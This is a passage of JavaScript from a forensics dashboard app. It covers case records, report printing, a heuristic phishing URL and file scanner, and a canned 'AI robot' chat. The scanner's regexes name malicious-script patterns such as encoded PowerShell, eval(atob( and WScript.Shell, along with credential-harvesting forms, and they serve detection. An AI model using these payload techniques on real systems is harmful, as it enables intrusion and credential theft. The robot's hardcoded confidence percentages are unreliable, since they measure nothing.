    win.document.write(`<!doctype html><html><head><title>Detect2night Case Report</title><meta charset="utf-8"><style>body{font:14px Arial,sans-serif;color:#171717;padding:32px;line-height:1.5}h2{font-size:24px}h3{margin:24px 0 8px;border-bottom:1px solid #bbb;padding-bottom:5px}.case-report-heading span{letter-spacing:2px;font-size:11px}.case-report-stats{display:flex;gap:24px;padding:14px;background:#eee}.case-report-stats span{display:flex;gap:8px}table{width:100%;border-collapse:collapse}th,td{text-align:left;border:1px solid #bbb;padding:8px;font-size:12px}.case-report-foot{margin-top:32px;color:#666;font-size:11px}@media print{body{padding:0}}</style></head><body>${content.innerHTML}</body></html>`);
    win.document.close(); win.focus(); win.print();
  }

  function printModalReport() {
    const content = document.querySelector("#modal-body .case-report-printable") || document.getElementById("modal-body");
    if (!content || !content.innerText.trim()) return;
    const win = window.open("", "_blank", "width=900,height=720");
    if (!win) { notify("Allow pop-ups to print the report."); return; }
    win.document.write(`<!doctype html><html><head><title>Detect2night Report</title><meta charset="utf-8"><style>body{font:14px Arial,sans-serif;color:#171717;padding:32px;line-height:1.55}h2{font-size:24px}h3{margin:22px 0 8px;border-bottom:1px solid #bbb;padding-bottom:5px}.kv-box{padding:10px;border:1px solid #ccc;margin:8px 0}.pill{font-weight:bold}li{margin:6px 0}@media print{body{padding:0}}</style></head><body>${content.innerHTML}</body></html>`);
    win.document.close(); win.focus(); win.print();
  }

  async function shareModalReport() {
    const content = document.getElementById("modal-body");
    if (!content || !content.innerText.trim()) return;
    const title = document.getElementById("modal-title").textContent || "Detect2night report";
    const text = `${title}\n\n${content.innerText.trim()}`;
    try {
      if (navigator.share) await navigator.share({ title, text });
      else if (navigator.clipboard && navigator.clipboard.writeText) {
        await navigator.clipboard.writeText(text);
        notify("Report copied. You can paste it into a message or email.");
      } else {
        downloadFile("detect2night-report.txt", text, "text/plain");
        notify("Report downloaded for sharing.");
      }
    } catch (err) {
      if (err && err.name !== "AbortError") notify("Could not open the share menu. Try printing or copying the report.");
    }
  }

  function showModalWithData(eyebrow, title, html) {
    const body = String(html || "").trim();
    const plain = body.replace(/<[^>]*>/g, "").replace(/&nbsp;/g, " ").trim();
    if (!plain) return false; // Empty / missing records never trigger a popup.
    document.getElementById("modal-card").classList.remove("case-records-modal");
    document.getElementById("modal-eyebrow").textContent = eyebrow || "Details";
    document.getElementById("modal-title").textContent = title || "Record details";
    document.getElementById("modal-body").innerHTML = body;
    document.getElementById("modal-backdrop").classList.remove("is-hidden");
    return true;
  }

  function showCustodyDialog(evId) {
    const ev = appState.evidence.find((e) => e.id === evId);
    if (!ev) return;
    const custodyHtml = `
      <div class="kv-box" style="margin-bottom:12px">
        <span>SHA-256 DIGEST</span>
        <strong class="hash-cell">${sanitize(ev.sha256)}</strong>
      </div>
      <div class="timeline-feed">
        ${(ev.custodyLog || []).map((entry) => `
          <div class="compact-row" style="align-items:flex-start">
            <div>
              <strong>${sanitize(entry.actor)}</strong>
              <div class="panel-sub">${sanitize(entry.action)}</div>
            </div>
            <span class="hash-cell">${sanitize(formatTime(entry.ts))}</span>
          </div>`).join("")}
      </div>
    `;
    showModalWithData("CHAIN OF CUSTODY", ev.id + " · " + ev.name, custodyHtml);
  }

  function rollNextCaseId() {
    const nums = appState.cases
      .map((c) => parseInt(String(c.id).split("-").pop(), 10))
      .filter((n) => Number.isFinite(n));
    const next = (nums.length ? Math.max(...nums) : 40) + 1;
    document.getElementById("case-id-input").value = "BDF-2026-" + String(next).padStart(3, "0");
  }

  async function submitNewCase(e) {
    e.preventDefault();
    const id = document.getElementById("case-id-input").value.trim().toUpperCase();
    const title = document.getElementById("case-title-input").value.trim();
    const investigator = document.getElementById("case-investigator-input").value.trim();
    const priority = document.getElementById("case-priority-input").value;
    const notes = document.getElementById("case-notes-input").value.trim() || "Digital forensics case record.";

    if (!id || !title || !investigator) {
      notify("Please fill Case ID, Case Title, and Lead Investigator.");
      return;
    }
    if (appState.cases.some((c) => c.id === id)) {
      notify("Case ID " + id + " already exists.");
      return;
    }

    const now = new Date().toISOString();
    appState.cases.unshift({
      id,
      title,
      investigator,
      priority,
      status: "Open",
      progress: 15,
      createdAt: now,
      notes
    });
    appState.activeCaseId = id;
    appState.timeline.unshift({
      id: "TL-" + String(appState.timeline.length + 1).padStart(2, "0"),
      caseId: id,
      timestamp: now.slice(0, 19),
      displayTime: now.slice(11, 19),
      date: now.slice(0, 10),
      category: "Case",
      severity: priority === "Critical" ? "High" : "Info",
      evidenceId: id,
      title: "Case record created · " + id,
      description: title + " opened by " + investigator + "."
    });

    await persist();
    e.target.reset();
    rollNextCaseId();
    document.getElementById("create-case-form").classList.add("is-hidden");
    selectedEvidenceId = null;
    updateSidebarState();
    renderCasesAndLab();
    notify("Case record " + id + " saved to JSON store.");
  }

  /* 3. Phishing File or Link Detector */
  function normalizeLeet(str) {
    return str
      .toLowerCase()
      .replace(/0/g, "o")
      .replace(/[1!|]/g, "i")
      .replace(/3/g, "e")
      .replace(/4|@/g, "a")
      .replace(/5|\$/g, "s")
      .replace(/7/g, "t")
      .replace(/rn/g, "m");
  }

  function analyzeUrlPhishing(rawUrl) {
    const trimmed = rawUrl.trim();
    const withProto = /^https?:\/\//i.test(trimmed) ? trimmed : "http://" + trimmed;
    let parsed;
    try {
      parsed = new URL(withProto);
    } catch (_) {
      return {
        kind: "link",
        target: trimmed,
        verdict: "DANGEROUS",
        score: 75,
        reasons: ["Malformed or obfuscated URL syntax cannot be safely parsed."],
        meta: { protocol: "Invalid", host: trimmed, path: "-" }
      };
    }

    let score = 0;
    const reasons = [];
    const host = parsed.hostname.toLowerCase();
    const fullLower = parsed.href.toLowerCase();
    const parts = host.split(".").filter(Boolean);
    const tld = parts.length > 1 ? parts[parts.length - 1] : "";

    if (parsed.username || parsed.password || trimmed.includes("@")) {
      score += 40;
      reasons.push("Embedded '@' credential/authority obfuscation hides the real destination host.");
    }

    if (/^\d{1,3}(\.\d{1,3}){3}$/.test(host) || host.includes(":")) {
      score += 38;
      reasons.push("Direct IP address host used instead of a verified domain name.");
    }

    if (parsed.protocol === "http:") {
      score += 18;
      reasons.push("Insecure HTTP protocol (no TLS encryption) detected.");
    }

    if (host.includes("xn--") || /[^\x00-\x7F]/.test(trimmed)) {
      score += 35;
      reasons.push("Punycode (xn--) or non-ASCII homograph characters detected in URL.");
    }

    if (parts.length >= 4) {
      score += 18;
      reasons.push(`Excessive subdomain depth (${parts.length} levels) commonly used to spoof brands.`);
    }

    if (HIGH_RISK_TLDS.has(tld)) {
      score += 24;
      reasons.push(`High-risk top-level domain '.${tld}' frequently abused in phishing campaigns.`);
    }

    if (URL_SHORTENERS.has(host)) {
      score += 26;
      reasons.push("URL shortener masks final destination; verify target before visiting.");
    }

    const normalizedHost = normalizeLeet(host);
    for (const entry of PROTECTED_BRANDS) {
      const isOfficial = entry.official.some((off) => host === off || host.endsWith("." + off));
      if (!isOfficial && (host.includes(entry.brand) || normalizedHost.includes(entry.brand))) {
        score += 42;
        reasons.push(`Brand spoofing / lookalike detected targeting '${entry.brand}' on unofficial domain '${host}'.`);
        break;
      }
    }

    const lureWords = ["login", "signin", "verify", "urgent", "suspend", "password", "otp", "wallet", "reset", "confirm"];
    const matchedLures = lureWords.filter((w) => fullLower.includes(w));
    if (matchedLures.length) {
      score += Math.min(24, matchedLures.length * 10);
      reasons.push(`Credential-lure keywords detected: ${matchedLures.join(", ")}.`);
    }

    if (/\.(exe|scr|bat|ps1|vbs|hta|msi|apk)(\?|$)/i.test(parsed.pathname)) {
      score += 38;
      reasons.push("URL points directly to an executable or script download.");
    }

    score = Math.min(100, score);
    const verdict = score >= 60 ? "DANGEROUS" : score >= 25 ? "SUSPICIOUS" : "SAFE";
    if (!reasons.length) {
      reasons.push("HTTPS transport enabled with clean domain structure and zero detected phishing indicators.");
    }

    return {
      kind: "link",
      target: trimmed,
      verdict,
      score,
      reasons,
      meta: {
        protocol: parsed.protocol.replace(":", "").toUpperCase(),
        host: parsed.host,
        path: parsed.pathname + parsed.search
      }
    };
  }

  function detectMagicBytes(bytes) {
    if (bytes.length >= 2 && bytes[0] === 0x4d && bytes[1] === 0x5a) return "EXE/PE (MZ)";
    if (bytes.length >= 4 && bytes[0] === 0x7f && bytes[1] === 0x45 && bytes[2] === 0x4c && bytes[3] === 0x46) return "ELF Binary";
    if (bytes.length >= 4 && bytes[0] === 0x25 && bytes[1] === 0x50 && bytes[2] === 0x44 && bytes[3] === 0x46) return "PDF (%PDF)";
    if (bytes.length >= 4 && bytes[0] === 0x50 && bytes[1] === 0x4b && bytes[2] === 0x03 && bytes[3] === 0x04) return "ZIP/OOXML (PK)";
    if (bytes.length >= 4 && bytes[0] === 0x89 && bytes[1] === 0x50 && bytes[2] === 0x4e && bytes[3] === 0x47) return "PNG Image";
    if (bytes.length >= 3 && bytes[0] === 0xff && bytes[1] === 0xd8 && bytes[2] === 0xff) return "JPEG Image";
    return "Text / Generic Data";
  }

  async function analyzeFilePhishing(name, sizeBytes, buffer) {
    const bytes = new Uint8Array(buffer);
    let sha256;
    try { sha256 = await calculateSha256(buffer); } catch (_) { sha256 = "Unavailable"; }
    const magic = detectMagicBytes(bytes);
    const lowerName = name.toLowerCase();
    const ext = (lowerName.split(".").pop() || "");

    let score = 0;
    const reasons = [];

    if (/\.(pdf|doc|docx|xls|xlsx|jpg|jpeg|png|txt|zip)\.(exe|scr|bat|cmd|ps1|vbs|vbe|js|jse|hta|msi|com)$/i.test(lowerName)) {
      score += 55;
      reasons.push("Double file extension spoofing detected — file disguises an executable behind a document/image extension.");
    }

    const dangerousExts = new Set(["exe", "scr", "bat", "cmd", "ps1", "vbs", "vbe", "js", "jse", "hta", "msi", "dll", "iso", "lnk", "chm"]);
    const macroExts = new Set(["docm", "xlsm", "pptm"]);
    if (dangerousExts.has(ext)) {
      score += 42;
      reasons.push(`High-risk executable/script extension '.${ext}' can run untrusted code.`);
    } else if (macroExts.has(ext)) {
      score += 30;
      reasons.push(`Macro-enabled Office document '.${ext}' commonly delivers phishing payloads.`);
    }

    if ((magic === "EXE/PE (MZ)" || magic === "ELF Binary") && !["exe", "dll", "scr", "msi", "bin", "elf"].includes(ext)) {
      score += 55;
      reasons.push(`FAKE FILE SIGNATURE: Extension claims '.${ext}' but header magic bytes belong to '${magic}'.`);
    } else if (magic === "EXE/PE (MZ)") {
      score += 25;
      reasons.push("Windows PE/MZ executable header confirmed.");
    }

    if (["html", "htm", "svg", "eml", "txt", "js", "vbs", "ps1", "bat"].includes(ext) || magic === "Text / Generic Data") {
      const textSample = new TextDecoder("utf-8", { fatal: false }).decode(bytes.slice(0, 128 * 1024));
      const textLower = textSample.toLowerCase();

      if (/<form[^>]+action\s*=\s*["']https?:\/\//i.test(textSample) || /type\s*=\s*["']password["']/i.test(textSample)) {
        score += 45;
        reasons.push("Credential harvesting form (<form> + password input) detected inside file content.");
      }
      if (/eval\s*\(\s*atob\s*\(|document\.write\s*\(\s*unescape|powershell\s+-enc|wscript\.shell|activexobject|invoke-expression/i.test(textSample)) {
        score += 40;
        reasons.push("Obfuscated script / encoded payload execution pattern detected.");
      }
      if (/http-equiv\s*=\s*["']refresh["']|window\.location\s*=/.test(textLower)) {
        score += 22;
        reasons.push("Automatic external URL redirect snippet found inside file.");
      }
      if (/account suspended|verify your account|confirm password|enter otp|urgent invoice/.test(textLower)) {
        score += 20;
        reasons.push("Phishing urgency / social-engineering lure text detected inside content.");
      }
    }

    score = Math.min(100, score);
    const verdict = score >= 60 ? "DANGEROUS" : score >= 25 ? "SUSPICIOUS" : "SAFE";
    if (!reasons.length) {
      reasons.push(`File signature (${magic}) matches extension '.${ext}' with no deceptive or malicious patterns found.`);
    }

    return {
      kind: "file",
      target: name,
      verdict,
      score,
      reasons,
      meta: {
        size: prettyBytes(sizeBytes),
        magic,
        sha256
      }
    };
  }

  async function recordPhishScan(scanObj) {
    const id = "PH-" + (201 + (appState.phishingScans || []).length);
    const entry = {
      id,
      kind: scanObj.kind,
      target: scanObj.target,
      verdict: scanObj.verdict,
      score: scanObj.score,
      scannedAt: new Date().toISOString(),
      reasons: scanObj.reasons,
      meta: scanObj.meta
    };
    appState.phishingScans.unshift(entry);
    latestPhishScan = entry;
    await persist();
    updateSidebarState();
    renderPhishingDetector();
    notify(`Scan complete: ${entry.verdict} (${entry.score}/100)`);
  }

  function renderPhishingDetector() {
    if (!latestPhishScan && appState.phishingScans && appState.phishingScans.length) {
      latestPhishScan = appState.phishingScans[0];
    }

    const actionsEl = document.getElementById("phish-result-actions");
    const bodyEl = document.getElementById("phish-verdict-body");

    if (!latestPhishScan) {
      actionsEl.innerHTML = "";
      bodyEl.innerHTML = `<div class="empty-state compact-empty"><p>Enter a URL or select a file above to check whether it is safe, fake, or dangerous.</p></div>`;
    } else {
      const scan = latestPhishScan;
      const canAttach = scan.verdict !== "SAFE";
      actionsEl.innerHTML = canAttach
        ? `<button class="btn btn-sm btn-primary" id="attach-phish-case-btn" type="button">+ Attach Threat to ${sanitize(getTargetCaseId())}</button>`
        : `<span class="pill pill-green">CLEAN CHECK</span>`;

      const metaRows = scan.kind === "link"
        ? `
          <div class="kv-box"><span>PROTOCOL</span><strong>${sanitize((scan.meta && scan.meta.protocol) || "URL")}</strong></div>
          <div class="kv-box"><span>HOST</span><strong>${sanitize((scan.meta && scan.meta.host) || scan.target)}</strong></div>
          <div class="kv-box"><span>PATH</span><strong>${sanitize((scan.meta && scan.meta.path) || "/")}</strong></div>`
        : `
          <div class="kv-box"><span>SIZE</span><strong>${sanitize((scan.meta && scan.meta.size) || "Sample")}</strong></div>
          <div class="kv-box"><span>SIGNATURE</span><strong>${sanitize((scan.meta && scan.meta.magic) || "Verified")}</strong></div>
          <div class="kv-box"><span>SHA-256</span><strong class="hash-cell">${sanitize(shortHash(scan.meta && scan.meta.sha256))}</strong></div>`;

      bodyEl.innerHTML = `
        <div class="verdict-card">
          <div class="verdict-banner">
            <div>
              <span class="mono-label">${sanitize(scan.id)} · ${scan.kind.toUpperCase()} ANALYSIS</span>
              <h3 style="margin:4px 0 0;word-break:break-all">${sanitize(scan.target)}</h3>
            </div>
            <div class="toolbar">
              <span class="pill ${badgeClass(scan.verdict)}">${sanitize(scan.verdict)} · RISK ${scan.score}/100</span>
            </div>
          </div>

          <div class="ev-detail-grid">${metaRows}</div>

          <div>
            <span class="mono-label" style="margin-bottom:6px">INSPECTION FINDINGS</span>
            <ul class="verdict-reasons">
              ${scan.reasons.map((r) => `<li>${sanitize(r)}</li>`).join("")}
            </ul>
          </div>
        </div>
      `;

      const attachBtn = document.getElementById("attach-phish-case-btn");
      if (attachBtn) {
        attachBtn.addEventListener("click", () => attachScanToCase(scan));
      }
    }

    const filter = document.getElementById("phish-filter-verdict").value;
    const rows = (appState.phishingScans || []).filter((s) => filter === "all" || s.verdict === filter);
    const tbody = document.getElementById("phish-history-tbody");

    tbody.innerHTML = rows.length
      ? rows.map((s) => `
        <tr>
          <td><code>${sanitize(s.id)}</code></td>
          <td><span class="pill">${sanitize(s.kind.toUpperCase())}</span></td>
          <td style="max-width:260px;word-break:break-all"><strong>${sanitize(s.target)}</strong></td>
          <td class="hash-cell">${s.score}/100</td>
          <td><span class="pill ${badgeClass(s.verdict)}">${sanitize(s.verdict)}</span></td>
          <td>${sanitize((s.reasons && s.reasons[0]) || "")}</td>
          <td><button class="btn btn-xs btn-ghost" data-phish-view="${sanitize(s.id)}" type="button">Inspect</button></td>
        </tr>`).join("")
      : `<tr><td colspan="7"><div class="empty-state compact-empty"><p>No scan history matching filter.</p></div></td></tr>`;
  }

  async function attachScanToCase(scan) {
    const caseId = getTargetCaseId();
    if (!caseId) return;
    const now = new Date().toISOString();
    appState.threats.unshift({
      id: "TH-" + (101 + appState.threats.length),
      caseId,
      category: scan.kind === "link" ? "Abnormal Browser Activity" : "Suspicious Files",
      severity: scan.verdict === "DANGEROUS" ? "Critical" : "High",
      title: `Phishing ${scan.kind === "link" ? "Link" : "File"}: ${scan.target.slice(0, 60)}`,
      evidenceId: caseId,
      score: scan.score,
      status: "Open",
      detail: scan.reasons.join(" ")
    });
    appState.timeline.unshift({
      id: "TL-" + String(appState.timeline.length + 1).padStart(2, "0"),
      caseId,
      timestamp: now.slice(0, 19),
      displayTime: now.slice(11, 19),
      date: now.slice(0, 10),
      category: "Anomaly",
      severity: scan.verdict === "DANGEROUS" ? "Critical" : "High",
      evidenceId: scan.id,
      title: `Phishing ${scan.verdict.toLowerCase()} detected`,
      description: `${scan.target} flagged (${scan.score}/100) and linked to ${caseId}.`
    });
    await persist();
    notify(`Attached ${scan.id} threat & timeline event to ${caseId}.`);
  }

  /* 4. Timeline (Same Timeline) */
  function renderTimelineList() {
    const q = document.getElementById("timeline-search").value.trim().toLowerCase();
    const cat = document.getElementById("timeline-category").value;
    const date = document.getElementById("timeline-date").value;
    const sort = document.getElementById("timeline-sort").value;

    const list = activeScopeItems(appState.timeline)
      .filter((ev) => {
        if (cat !== "all" && ev.category !== cat) return false;
        if (date && ev.date !== date) return false;
        if (q && !(ev.title + " " + ev.description + " " + ev.evidenceId).toLowerCase().includes(q)) return false;
        return true;
      })
      .sort((a, b) => (sort === "asc" ? a.timestamp.localeCompare(b.timestamp) : b.timestamp.localeCompare(a.timestamp)));

    const density = new Array(12).fill(0);
    list.forEach((ev) => {
      const h = parseInt((ev.displayTime || "00").slice(0, 2), 10);
      if (Number.isFinite(h)) density[Math.min(11, Math.floor(h / 2))]++;
    });
    const maxD = Math.max(...density, 1);

    document.getElementById("timeline-density").innerHTML = density.map((count, i) => {
      const h = count ? Math.max(16, Math.round((count / maxD) * 100)) : 4;
      const lbl = String(i * 2).padStart(2, "0") + "h";
      return `
        <div class="density-col" title="${lbl}: ${count} events">
          <div class="density-bar-wrap"><div class="density-bar" style="height:${h}%"></div></div>
          <span class="density-label">${lbl}</span>
        </div>`;
    }).join("");

    const feed = document.getElementById("timeline-feed");
    const empty = document.getElementById("timeline-empty");
    if (!list.length) {
      feed.innerHTML = "";
      empty.classList.remove("is-hidden");
      return;
    }
    empty.classList.add("is-hidden");

    feed.innerHTML = list.map((ev) => `
      <div class="timeline-card">
        <div class="tl-ts">${sanitize(ev.date)}<br><strong>${sanitize(ev.displayTime)} UTC</strong></div>
        <div class="tl-node sev-${sanitize(ev.severity)}" aria-hidden="true"></div>
        <div class="tl-content">
          <h3>${sanitize(ev.title)}</h3>
          <p>${sanitize(ev.description)}</p>
        </div>
        <div class="tl-tags">
          <span class="pill pill-cyan">${sanitize(ev.category)}</span>
          <span class="pill ${badgeClass(ev.severity)}">${sanitize(ev.severity)}</span>
          <span class="pill">${sanitize(ev.evidenceId)}</span>
        </div>
      </div>`).join("");
  }

  /* 5. Reports (Shortened Report + Straight Alignment) */
  function renderReportConsole() {
    const sel = document.getElementById("report-case-select");
    const prev = sel.value;
    sel.innerHTML = appState.cases
      .map((c) => `<option value="${sanitize(c.id)}">${sanitize(c.id)} — ${sanitize(c.title)}</option>`)
      .join("");

    if (prev && appState.cases.some((c) => c.id === prev)) {
      sel.value = prev;
    } else if (appState.activeCaseId !== "ALL" && appState.cases.some((c) => c.id === appState.activeCaseId)) {
      sel.value = appState.activeCaseId;
    }

    renderShortReport();
  }

  function getShortReportData() {
    const cid = document.getElementById("report-case-select").value;
    const caseObj = appState.cases.find((c) => c.id === cid) || appState.cases[0];
    const includeEv = document.getElementById("rep-inc-ev").checked;
    const includeTh = document.getElementById("rep-inc-th").checked;
    const includeTl = document.getElementById("rep-inc-tl").checked;
    const notes = document.getElementById("report-notes-input").value.trim();

    const evidence = includeEv ? appState.evidence.filter((e) => e.caseId === caseObj.id) : [];
    const findings = includeTh ? appState.threats.filter((t) => t.caseId === caseObj.id).slice(0, 4) : [];
    const timeline = includeTl
      ? appState.timeline
          .filter((t) => t.caseId === caseObj.id)
          .slice()
          .sort((a, b) => b.timestamp.localeCompare(a.timestamp))
          .slice(0, 5)
      : [];

    return {
      caseObj,
      evidence,
      findings,
      timeline,
      notes: notes || caseObj.notes,
      generatedAt: new Date().toISOString()
    };
  }

  function renderShortReport() {
    const data = getShortReportData();
    const verifiedCount = data.evidence.filter((e) => e.verification === "VERIFIED").length;
    const sheet = document.getElementById("report-preview-sheet");

    sheet.innerHTML = `
      <div class="report-banner">
        <div>
          <div class="eyebrow">DETECT2NIGHT · FORENSIC REPORT</div>
          <h2 style="margin:5px 0 3px">${sanitize(data.caseObj.id)} — ${sanitize(data.caseObj.title)}</h2>
          <div class="panel-sub">Lead: ${sanitize(data.caseObj.investigator)} · Priority: ${sanitize(data.caseObj.priority)} · Status: ${sanitize(data.caseObj.status)}</div>
        </div>
        <div style="text-align:right">
          <span class="pill ${badgeClass(data.caseObj.priority)}">${sanitize(data.caseObj.status)}</span>
          <div class="panel-sub" style="margin-top:6px">${sanitize(formatTime(data.generatedAt))}</div>
        </div>
      </div>

      <div class="report-kpi-strip">
        <div class="report-kpi-box"><span>EVIDENCE</span><strong>${data.evidence.length}</strong></div>
        <div class="report-kpi-box"><span>VERIFIED</span><strong>${verifiedCount}/${data.evidence.length}</strong></div>
        <div class="report-kpi-box"><span>FINDINGS</span><strong>${data.findings.length}</strong></div>
        <div class="report-kpi-box"><span>EVENTS</span><strong>${data.timeline.length}</strong></div>
      </div>

      <div class="report-section">
        <h3>1. Executive Conclusion</h3>
        <p style="margin:0;color:var(--text-soft);font-size:13px">${sanitize(data.notes)}</p>
      </div>

      ${data.evidence.length ? `
        <div class="report-section">
          <h3>2. Evidence &amp; SHA-256</h3>
          <div class="table-wrap">
            <table class="data-table">
              <thead><tr><th>ID</th><th>File</th><th>SHA-256 (Short)</th><th>Status</th></tr></thead>
              <tbody>
                ${data.evidence.map((e) => `
                  <tr>
                    <td><code>${sanitize(e.id)}</code></td>
                    <td>${sanitize(e.name)}</td>
                    <td class="hash-cell">${sanitize(e.sha256.slice(0, 16))}…</td>
                    <td><span class="pill ${badgeClass(e.verification)}">${sanitize(e.verification)}</span></td>
                  </tr>`).join("")}
              </tbody>
            </table>
          </div>
        </div>` : ""}

      ${data.findings.length ? `
        <div class="report-section">
          <h3>3. Top Findings</h3>
          <ul style="margin:0;padding-left:18px;display:grid;gap:5px;font-size:12.5px;color:var(--text-soft)">
            ${data.findings.map((f) => `<li><strong>[${sanitize(f.severity)}]</strong> ${sanitize(f.title)}</li>`).join("")}
          </ul>
        </div>` : ""}

      ${data.timeline.length ? `
        <div class="report-section">
          <h3>4. Key Timeline</h3>
          <ul style="margin:0;padding-left:18px;display:grid;gap:5px;font-size:12.5px;color:var(--text-soft)">
            ${data.timeline.map((t) => `<li><code>${sanitize(t.displayTime)}</code> ${sanitize(t.title)}</li>`).join("")}
          </ul>
        </div>` : ""}
    `;
  }

  /* 6. Floating AI Robot (Dashboard) */
  function populateAiScope() {
    const sel = document.getElementById("ai-evidence-select");
    const curr = sel.value;
    sel.innerHTML =
      appState.cases.map((c) => `<option value="${sanitize(c.id)}">Case · ${sanitize(c.id)} (${sanitize(c.priority)})</option>`).join("") +
      appState.evidence.map((e) => `<option value="${sanitize(e.id)}">Evidence · ${sanitize(e.id)} (${sanitize(e.name)})</option>`).join("");

    if (curr && [...sel.options].some((o) => o.value === curr)) {
      sel.value = curr;
    } else if (appState.activeCaseId !== "ALL") {
      sel.value = appState.activeCaseId;
    }

    if (!chatLog.length) {
      chatLog.push({
        role: "assistant",
        confidence: 92,
        title: "AI Forensics Robot",
        summary: "Ready under your dashboard. Pick a case or evidence item above to analyze risks and timeline links.",
        bullets: ["Click a quick chip or type a question below."]
      });
    }
    renderAiFeed();
  }

  function sendAiMessage(prompt) {
    const text = prompt.trim();
    if (!text) return;
    chatLog.push({ role: "user", text });
    renderAiFeed();

    const target = document.getElementById("ai-evidence-select").value;
    const ev = appState.evidence.find((e) => e.id === target);
    const caseId = ev ? ev.caseId : target;
    const threats = appState.threats.filter((t) => (ev ? t.evidenceId === ev.id || t.caseId === ev.caseId : t.caseId === caseId));
    const events = appState.timeline.filter((tl) => tl.caseId === caseId).slice(0, 2);

    const conf = threats.some((t) => t.severity === "Critical") ? 94 : 87;
    const bullets = [];
    if (threats.length) {
      threats.slice(0, 2).forEach((t) => bullets.push(`[${t.severity}] ${t.title}: ${t.detail}`));
    } else {
      bullets.push("No high-risk anomalies linked; stored SHA-256 records remain clean.");
    }
    if (events.length) {
      bullets.push("Timeline: " + events.map((x) => `${x.displayTime} (${x.title})`).join(" → "));
    }
    if (/next|step|action/i.test(text)) {
      bullets.push("Next Step: Verify hashes in Case Record Management or scan suspicious links in Phishing Detector.");
    }

    setTimeout(() => {
      chatLog.push({
        role: "assistant",
        confidence: conf,
        title: `Analysis · ${target}`,
        summary: ev
          ? `${ev.id} (${ev.name}) · Status: ${ev.verification} · Hash: ${ev.sha256.slice(0, 12)}…`
          : `Summary for ${caseId} across ${appState.evidence.filter((x) => x.caseId === caseId).length} stored evidence items.`,
        bullets
      });
      renderAiFeed();
    }, 220);
  }

  function renderAiFeed() {
    const box = document.getElementById("ai-messages");
    box.innerHTML = chatLog.map((m) => {
      if (m.role === "user") {
        return `<div class="ai-msg user">${sanitize(m.text)}</div>`;
      }
      return `
        <div class="ai-msg assistant">
          <div class="ai-msg-head"><strong>${sanitize(m.title)}</strong><span class="pill pill-cyan">BOT</span></div>
          <p style="margin:0 0 6px;color:var(--text-soft)">${sanitize(m.summary)}</p>
          <ul style="margin:0;padding-left:16px;display:grid;gap:4px;color:var(--text-soft)">
            ${(m.bullets || []).map((b) => `<li>${sanitize(b)}</li>`).join("")}
          </ul>
          <div class="confidence-meter">
            <div class="progress-item-head"><span>Confidence</span><strong>${m.confidence}%</strong></div>
            <div class="progress-track"><div class="progress-fill" style="width:${m.confidence}%"></div></div>
          </div>
        </div>`;
    }).join("");
    box.scrollTop = box.scrollHeight;
  }


  /* Notes: browser-local, automatically saved */
  function renderNotes() {
    const editor = document.getElementById("notes-editor");
    if (!editor) return;
    if (editor.dataset.loaded !== "yes") {
      editor.value = localStorage.getItem(userKey(NOTES_KEY)) || "";
      editor.dataset.loaded = "yes";
    }
  }

  /* Authentication and user-scoped cloud storage */
  let authenticatedUser = null;

  /* Browser-local notes/photos are stored per user so accounts on the same browser never see each other's. */
  const NOTES_KEY = "detect2night-notes";
  const PHOTOS_KEY = "detect2night-note-photos";
  let notePhotos = [];

  function userKey(base) {
    return base + ":" + (authenticatedUser && authenticatedUser.id ? authenticatedUser.id : "anonymous");
  }

  function drawNotePhotos() {
    const photoBox = document.getElementById("assistant-note-photos");
    if (!photoBox) return;
    photoBox.innerHTML = notePhotos.map((src, i) => `<figure class="assistant-note-photo"><img src="${src}" alt="Investigation note attachment ${i + 1}"><button type="button" data-remove-note-photo="${i}" aria-label="Remove photo">×</button></figure>`).join("");
  }

  function loadUserNotes() {
    const text = localStorage.getItem(userKey(NOTES_KEY)) || "";
    try { notePhotos = JSON.parse(localStorage.getItem(userKey(PHOTOS_KEY)) || "[]"); } catch (_) { notePhotos = []; }
    if (!Array.isArray(notePhotos)) notePhotos = [];
    const editor = document.getElementById("notes-editor");
    const assistant = document.getElementById("assistant-notes-editor");
    if (editor) { editor.value = text; editor.dataset.loaded = "yes"; }
    if (assistant) assistant.value = text;
    drawNotePhotos();
  }

  /* Wipes every piece of per-user state held in memory or on screen. Called on sign-in and sign-out. */
  function resetSessionUi() {
    const byId = (id) => document.getElementById(id);
    selectedEvidenceId = null;
    stagedItem = null;
    latestPhishScan = null;
    chatLog = [];
    currentView = "dashboard";
    clearStagedEvidence();
    ["login-password", "global-search", "case-search", "case-title-input", "case-investigator-input", "case-notes-input", "ev-note-input", "phish-url-input", "timeline-search", "report-notes-input", "ai-input"]
      .forEach((id) => { const el = byId(id); if (el) el.value = ""; });
    ["case-filter-status", "case-filter-priority", "phish-filter-verdict"]
      .forEach((id) => { const el = byId(id); if (el) el.value = "all"; });
    const clearHtml = ["ai-messages", "ai-evidence-select", "lab-meta-grid", "modal-body", "phish-verdict-body", "phish-result-actions"];
    clearHtml.forEach((id) => { const el = byId(id); if (el) el.innerHTML = ""; });
    const modal = byId("modal-backdrop"); if (modal) modal.classList.add("is-hidden");
    const panel = byId("ai-robot-panel"); if (panel) panel.classList.add("is-hidden");
    const toggle = byId("ai-robot-toggle"); if (toggle) toggle.setAttribute("aria-expanded", "false");
    const form = byId("create-case-form"); if (form) form.classList.add("is-hidden");
    notePhotos = [];
    ["notes-editor", "assistant-notes-editor"].forEach((id) => {
      const el = byId(id);
      if (el) { el.value = ""; delete el.dataset.loaded; }
    });
    drawNotePhotos();
    setMenuOpen(false);
  }
  function showLogin(message) {
    document.getElementById("login-view").classList.remove("is-hidden");
    document.getElementById("landing-view").classList.add("is-hidden");
    document.getElementById("app-shell").classList.add("is-hidden");
    const err = document.getElementById("login-error");
    if (err) err.textContent = message || "";
  }
  function showLanding() {
    document.getElementById("login-view").classList.add("is-hidden");
    document.getElementById("landing-view").classList.remove("is-hidden");
    document.getElementById("app-shell").classList.add("is-hidden");
    renderLandingSnapshot();
  }
  async function authenticate(mode) {
    const email = document.getElementById("login-email").value.trim();
    const password = document.getElementById("login-password").value;
    const errorBox = document.getElementById("login-error");
    const submit = document.getElementById("login-submit-btn");
    errorBox.textContent = "";
    if (!email || !password) { errorBox.textContent = "Enter your email and password."; return; }
    submit.disabled = true;
    try {
      const result = mode === "signup" ? await window.Detect2nightAuth.signUp(email, password) : await window.Detect2nightAuth.signIn(email, password);
      const user = result.user;
      if (!user || !result.session) {
        errorBox.textContent = "Account created. Check your email to confirm it, then sign in.";
        return;
      }
      const nextState = await window.JsonStorage.initForUser(user.id);
      resetSessionUi();
      authenticatedUser = user;
      appState = nextState;
      loadUserNotes();
      updateSidebarState();
      updateStorageBadge();
